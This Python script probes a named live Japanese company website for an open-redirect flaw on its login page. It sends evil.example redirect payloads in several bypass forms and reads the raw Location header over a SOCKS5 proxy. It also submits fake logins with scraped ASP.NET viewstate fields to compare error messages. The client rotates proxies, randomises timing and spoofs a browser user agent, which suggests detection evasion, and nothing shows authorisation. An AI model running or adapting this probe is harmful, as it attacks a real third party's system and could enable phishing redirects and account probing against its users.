"""精确验证开放重定向：是否真的 302 到 evil.example（不是只回显）。

做法：完成一次"登录成功与否无关"的流程——直接看 Login.aspx 在带 nurl
时，服务端是否在任何响应里发出 Location: evil.example。

另外：用 2 个不同登录输入看响应大小差异（可能是错误消息差）。
"""
import re
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"

c = Client(rotate_every=6, min_gap=0.7, max_gap=1.4)
c.new_session()
c.get(B + "/", fetch_site="none")

print("## A. 检查 Login.aspx 里的 nurl 是否只是回显")
CANDS = [
    "https://evil.example/",
    "//evil.example/",
    "/\\evil.example/",
]
for n in CANDS:
    r = c.get(B + "/Form/Login.aspx?nurl=" + quote(n, safe=""),
              fetch_site="same-origin", referer=B + "/")
    # 找所有 evil.example 出现位置
    occ = []
    for m in re.finditer(r"evil\.example", r.text):
        s = max(0, m.start() - 80)
        occ.append(re.sub(r"\s+", " ", r.text[s:m.end() + 40]))
    print(f"\n  nurl={n!r}  status={r.status}")
    for o in occ[:3]:
        print(f"    ...{o}...")

print("\n## B. 检查服务器是否会发 Location: evil（不带重定向跟随）")
# 用 urllib 的 no-redirect 看 302 的 Location 头
pass
try:
    import http.client, ssl
    from shield.proxy import Socks5
    s = Socks5()
    sock = s.connect("marutaka-iryo.co.jp", 443, timeout=25)
    ctx = ssl.create_default_context()
    ss = ctx.wrap_socket(sock, server_hostname="marutaka-iryo.co.jp")
    path = "/Form/Login.aspx?nurl=" + quote("https://evil.example/", safe="")
    ss.sendall(f"GET {path} HTTP/1.1\r\nHost: marutaka-iryo.co.jp\r\n"
               f"User-Agent: Mozilla/5.0 Chrome/131\r\nAccept: text/html\r\n"
               f"Accept-Encoding: identity\r\nConnection: close\r\n\r\n".encode())
    data = b""
    while True:
        ch = ss.recv(65536)
        if not ch:
            break
        data += ch
    head = data.split(b"\r\n\r\n")[0].decode("latin-1")
    print("  status:", head.splitlines()[0])
    for line in head.splitlines():
        if line.lower().startswith("location"):
            print("  ", line)
    ss.close()
except Exception as e:
    print("  EXC", e)

print("\n## C. 登录响应差异（错误消息）")
r = c.get(B + "/Form/Login.aspx", fetch_site="same-origin", referer=B + "/")


def hidden(html):
    out = {}
    for m in re.finditer(r'<input[^>]*type="hidden"[^>]*>', html, re.I):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag)
        v = re.search(r'value="([^"]*)"', tag)
        if n:
            out[n.group(1)] = v.group(1) if v else ""
    return out


hd = hidden(r.text)
base = {
    "__EVENTTARGET": "", "__EVENTARGUMENT": "",
    "__VIEWSTATE": hd.get("__VIEWSTATE", ""),
    "__VIEWSTATEGENERATOR": hd.get("__VIEWSTATEGENERATOR", ""),
    "__EVENTVALIDATION": hd.get("__EVENTVALIDATION", ""),
    "ctl00$ContentPlaceHolder1$cbAutoCompleteLoginIdFlg": "on",
}

for tag, uid, pw in (("empty", "", ""),
                     ("badmail", "nobody@example.com", "WrongPass123"),
                     ("badfmt", "notanemail", "x")):
    f = dict(base)
    f["ctl00$ContentPlaceHolder1$tbLoginIdInMailAddr"] = uid
    f["ctl00$ContentPlaceHolder1$tbPassword"] = pw
    rr = c.post(B + "/Form/Login.aspx", f,
                referer=B + "/Form/Login.aspx", fetch_site="same-origin")
    # 抽出可见的错误提示
    msgs = re.findall(r'<(?:span|div|p)[^>]*(?:error|err|message|alert)[^>]*>\s*([^<]{2,120})</',
                      rr.text, re.I)
    msgs = [m.strip() for m in msgs if m.strip()][:3]
    print(f"  {tag:8} {rr.status} {len(rr.body)}B msgs={msgs}")
